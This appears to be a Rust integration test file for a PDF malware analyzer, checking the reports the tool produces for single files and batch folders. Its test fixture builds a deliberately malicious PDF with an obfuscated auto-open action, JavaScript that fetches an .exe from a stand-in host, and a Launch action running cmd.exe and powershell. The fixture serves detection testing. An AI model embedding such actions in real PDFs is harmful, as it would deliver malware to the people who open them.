//! Runs the program on PDFs that are put together here, and reads the reports it saves.

use serde_json::Value;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

fn analyzer() -> Command {
    Command::new(env!("CARGO_BIN_EXE_pdf_malware_analyzer"))
}

/// An empty folder for one test.
fn folder(name: &str) -> PathBuf {
    let folder = Path::new(env!("CARGO_TARGET_TMPDIR")).join(name);
    let _ = fs::remove_dir_all(&folder);
    fs::create_dir_all(&folder).unwrap();
    folder
}

/// A PDF with the given numbered objects.
fn pdf(objects: &[(u32, &str)]) -> Vec<u8> {
    let mut data = String::from("%PDF-1.4\n");
    for (number, body) in objects {
        data.push_str(&format!("{number} 0 obj\n{body}\nendobj\n"));
    }
    let table = data.len();
    data.push_str(&format!(
        "xref\n0 1\n0000000000 65535 f \ntrailer\n<< /Root 1 0 R >>\nstartxref\n{table}\n%%EOF\n"
    ));
    data.into_bytes()
}

const PAGES: [(u32, &str); 2] = [
    (2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
    (3, "<< /Type /Page /Parent 2 0 R >>"),
];

fn harmless() -> Vec<u8> {
    let mut objects = vec![(1, "<< /Type /Catalog /Pages 2 0 R >>")];
    objects.extend(PAGES);
    pdf(&objects)
}

fn harmful() -> Vec<u8> {
    let mut objects = vec![(1, "<< /Type /Catalog /Pages 2 0 R /Open#41ction 4 0 R >>")];
    objects.extend(PAGES);
    objects.push((4, "<< /Type /Action /S /JavaScript /JS (app.launchURL\\(\"http://example.test/a.exe\"\\);) >>"));
    objects.push((
        5,
        "<< /Type /Action /S /Launch /Win << /F (cmd.exe) /P (/c powershell) >> >>",
    ));
    objects.push((
        6,
        "<< /Type /Action /S /URI /URI (http://198.51.100.7/login) >>",
    ));
    pdf(&objects)
}

fn text(output: &Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    )
}

/// The reports in a folder whose names end as given.
fn saved(folder: &Path, ending: &str) -> Vec<PathBuf> {
    let mut found: Vec<PathBuf> = fs::read_dir(folder)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .filter(|path| {
            path.file_name()
                .unwrap()
                .to_string_lossy()
                .ends_with(ending)
        })
        .collect();
    found.sort();
    found
}

fn json(path: &Path) -> Value {
    serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap()
}

#[test]
fn one_file_is_analyzed_without_any_other_program() {
    let folder = folder("one_file");
    let file = folder.join("suspect.pdf");
    fs::write(&file, harmful()).unwrap();
    let reports = folder.join("reports");

    // With an empty PATH no other program could be found, if one were looked for
    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&reports)
        .env("PATH", "")
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(
        text(&output).contains("Severity: high"),
        "{}",
        text(&output)
    );

    let report = json(&saved(&reports, ".json")[0]);
    let features = &report["features"];
    assert_eq!(report["triage"]["severity"], "high");
    assert_eq!(features["pdfid_counts"]["/JS"], 1);
    assert_eq!(features["pdfid_counts"]["/Launch"], 1);
    assert_eq!(features["pdfid_counts"]["/OpenAction"], 1);
    assert_eq!(features["pdfid_hidden_counts"]["/OpenAction"], 1);
    assert_eq!(features["pdfid_meta_counts"]["obj"], 6);
    assert!(features["entropy"]["total"].as_f64().unwrap() > 0.0);
    assert_eq!(features["action_types"]["JavaScript"], 1);
    assert_eq!(features["action_types"]["Launch"], 1);
    assert_eq!(features["uri_object_ids"], serde_json::json!([6]));
    assert_eq!(features["unreferenced_object_count"], 2);
    assert_eq!(
        features["urls"],
        serde_json::json!(["http://198.51.100.7/login", "http://example.test/a.exe"])
    );
    assert_eq!(features["encryption"], Value::Null);
    assert_eq!(report["metadata"]["size_bytes"], harmful().len());
    // The parts of the report that held the output of other programs are gone
    assert!(report.get("tools").is_none() && report.get("commands").is_none());

    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(
        written.contains("/OpenAction: 1 (1 hidden with #xx codes)"),
        "{written}"
    );
    assert!(
        written.contains("Encryption\n----------\nNone"),
        "{written}"
    );
}

#[test]
fn a_folder_is_analyzed_file_by_file() {
    let folder = folder("batch");
    fs::write(folder.join("a_harmless.pdf"), harmless()).unwrap();
    fs::write(folder.join("b_harmful.PDF"), harmful()).unwrap();
    fs::write(folder.join("notes.txt"), "not a PDF").unwrap();
    fs::create_dir(folder.join("deeper")).unwrap();
    fs::write(folder.join("deeper").join("c_harmful.pdf"), harmful()).unwrap();
    let reports = folder.join("reports");

    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .args(["--workers", "2", "-o"])
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let batch = json(
        &saved(&reports, ".json")
            .into_iter()
            .find(|path| {
                path.file_name()
                    .unwrap()
                    .to_string_lossy()
                    .starts_with("batch_")
            })
            .unwrap(),
    );
    assert_eq!(batch["summary"]["total_files"], 2);
    assert_eq!(batch["summary"]["errors"], 0);
    assert_eq!(batch["summary"]["severity_counts"]["high"], 1);
    assert_eq!(batch["summary"]["severity_counts"]["informational"], 1);
    assert_eq!(batch["files"][0]["relative_path"], "a_harmless.pdf");

    // With --recursive the file in the folder below is read too
    let deeper = folder.join("reports_deeper");
    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .arg("--recursive")
        .arg("-o")
        .arg(&deeper)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(text(&output).contains("3 PDF(s)"), "{}", text(&output));
}

#[test]
fn wrong_use_is_refused() {
    let folder = folder("wrong_use");
    let reports = folder.join("reports");
    let missing = analyzer()
        .arg(folder.join("missing.pdf"))
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert_eq!(missing.status.code(), Some(2), "{}", text(&missing));
    assert!(text(&missing).contains("file not found"));

    let nothing = analyzer().arg("-o").arg(&reports).output().unwrap();
    assert_eq!(nothing.status.code(), Some(2));

    // The option of earlier versions for the tools they ran is still taken
    fs::write(folder.join("a.pdf"), harmless()).unwrap();
    let output = analyzer()
        .arg(folder.join("a.pdf"))
        .args(["--timeout", "5", "-o"])
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(
        text(&output).contains("--timeout is no longer used"),
        "{}",
        text(&output)
    );
}
